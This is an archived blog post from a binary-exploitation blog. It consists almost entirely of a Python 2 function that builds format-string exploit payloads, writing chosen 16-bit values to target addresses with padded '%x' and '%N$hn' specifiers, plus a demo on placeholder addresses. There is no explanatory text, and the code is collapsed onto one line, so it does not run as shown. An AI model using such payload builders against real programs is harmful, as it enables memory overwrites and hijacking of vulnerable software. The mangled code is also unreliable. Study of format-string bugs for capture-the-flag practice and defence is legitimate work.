---
title: fmt_str write func
author: f1r
blog_name: Flier's Blog
blog_url: https://f1r.github.io/
source_url: https://f1r.github.io/2017/10/16/fmt-str-write-func
published_at: '2017-10-16'
archived_at: '2027-01-01'
category: 03-binary-reverse
tags:
- PWN
- FORMAT STRING
summary: '12345678910111213141516171819202122def format(writes, idx, address_string): printed = len(address_string) payload
  = "" for where, what in sorted(writes.items(),...'
license: 版权归原作者所有
content_hash: sha256:98380654087a4d35ff75f036e8fa9a812432172b061bb259f90753d1c3ed0879
---

> **原文标题**：fmt_str write func
> **作者 / 博客**：f1r（[Flier's Blog](https://f1r.github.io/)）
> **原文链接**：<https://f1r.github.io/2017/10/16/fmt-str-write-func>
> **发布日期**：2017-10-16 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

```python
def format(writes, idx, address_string):    printed = len(address_string)    payload = ""    for where, what in sorted(writes.items(),key = lambda tmp:tmp[1]):        print where, what        to_add = (what - printed) &0xffff        if to_add > 0:            if to_add < 8:                payload += (what-printed) * 'a'            else:                payload += '%0' + str(to_add) + 'x'        payload += '%' + str(where + idx) + '$hn'        printed += to_add    return  address_string + payloadwrites = {}writes[0] = (0x12345678 >> 16) & 0xffffwrites[1] = 0x12345678 & 0xffffwrites[2] = (0x12abcdef >> 16) & 0xffffwrites[3] = 0x12abcdef & 0xffffaddr_string = '\x12\x34\x56\x78' + '\x12\x34\x56\x78' + '\x12\x34\x56\x78' + '\x12\x34\x56\x78'print format(writes, 0, addr_string)
```

![](./images/01.webp)
